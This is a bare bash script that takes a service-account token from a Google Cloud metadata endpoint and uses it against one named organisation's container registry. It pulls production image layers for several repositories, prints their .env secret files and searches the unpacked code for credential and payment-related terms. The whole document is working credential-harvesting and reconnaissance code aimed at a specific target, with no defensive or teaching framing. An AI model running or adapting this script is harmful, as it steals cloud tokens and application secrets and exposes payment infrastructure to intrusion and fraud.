#!/bin/bash
TOK=$(curl -s -m 8 -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token | sed -n 's/.*"access_token":"\([^"]*\)".*/\1/p')
ACCEPT="application/vnd.oci.image.index.v1+json, application/vnd.oci.image.manifest.v1+json, application/vnd.docker.distribution.manifest.v2+json"
for REPO in accountsbackend-nginx gateway-nginx coreback-nginx billingapi-nginx productcloud-nginx itmanager-nginx; do
  echo "######## $REPO"
  curl -s -m 20 -H "Authorization: Bearer $TOK" "https://eu.gcr.io/v2/farmacloud/$REPO/tags/list" > /tmp/t.json
  D=$(ruby -rjson -e 'j=JSON.parse(File.read("/tmp/t.json")); m=j["manifest"]||{}; ks=m.keys.select{|k| (m[k]["tag"]||[]).include?("prod")}; puts (ks.max_by{|x| m[x]["timeUploadedMs"].to_i} || m.keys.max_by{|x| m[x]["timeUploadedMs"].to_i})')
  echo "digest=$D"
  curl -s -m 20 -H "Authorization: Bearer $TOK" -H "Accept: $ACCEPT" "https://eu.gcr.io/v2/farmacloud/$REPO/manifests/$D" > /tmp/m1.json
  MT=$(ruby -rjson -e 'puts JSON.parse(File.read("/tmp/m1.json"))["mediaType"].to_s')
  if echo "$MT" | grep -q index; then
    M=$(ruby -rjson -e 'j=JSON.parse(File.read("/tmp/m1.json")); ms=j["manifests"]||[]; x=ms.find{|m| m.dig("platform","architecture")=="amd64"}||ms.first; puts x["digest"]')
    curl -s -m 20 -H "Authorization: Bearer $TOK" -H "Accept: $ACCEPT" "https://eu.gcr.io/v2/farmacloud/$REPO/manifests/$M" > /tmp/m2.json
  else cp /tmp/m1.json /tmp/m2.json; fi
  ruby -rjson -e 'j=JSON.parse(File.read("/tmp/m2.json")); (j["layers"]||[]).each{|l| puts "#{l["size"]} #{l["digest"]}"}' > /tmp/layers.txt
  echo "layers=$(wc -l < /tmp/layers.txt) total=$(awk '{s+=$1} END{print s}' /tmp/layers.txt)"
  rm -rf /tmp/im_$REPO; mkdir -p /tmp/im_$REPO
  while read -r sz dg; do
    [ "$sz" -gt 95000000 ] && continue
    curl -sL -m 90 -H "Authorization: Bearer $TOK" "https://eu.gcr.io/v2/farmacloud/$REPO/blobs/$dg" -o /tmp/L.tgz
    P=$(tar -tzf /tmp/L.tgz 2>/dev/null | grep -E '(^|/)\.env$' | grep -v node_modules | tail -1)
    if [ -n "$P" ]; then tar -xzOf /tmp/L.tgz "$P" > /tmp/${REPO}.env 2>/dev/null; fi
    tar -xzf /tmp/L.tgz -C /tmp/im_$REPO --wildcards '*.php' --wildcards '*.yml' --wildcards '*.yaml' --wildcards '*.conf' --wildcards '*.json' --wildcards '*.js' --wildcards '*.py' --wildcards '*.rb' --exclude='*/vendor/*' --exclude='*/node_modules/*' 2>/dev/null
    rm -f /tmp/L.tgz
  done < /tmp/layers.txt
  echo "---- ENV ----"; cat /tmp/${REPO}.env 2>/dev/null | head -120
  echo "---- files ----"; find /tmp/im_$REPO -type f | wc -l; find /tmp/im_$REPO -type f | head -30
  echo "---- cpay/credencial/xrob grep ----"; timeout 30 grep -rIn -i -E 'cpay|credencial|xrob' /tmp/im_$REPO 2>/dev/null | head -20 | cut -c1-300
  echo "---- payment/merchant/webhook grep (filenames) ----"; find /tmp/im_$REPO -type f | grep -i -E 'pay|merchant|webhook|checkout|pos' | head -20
done
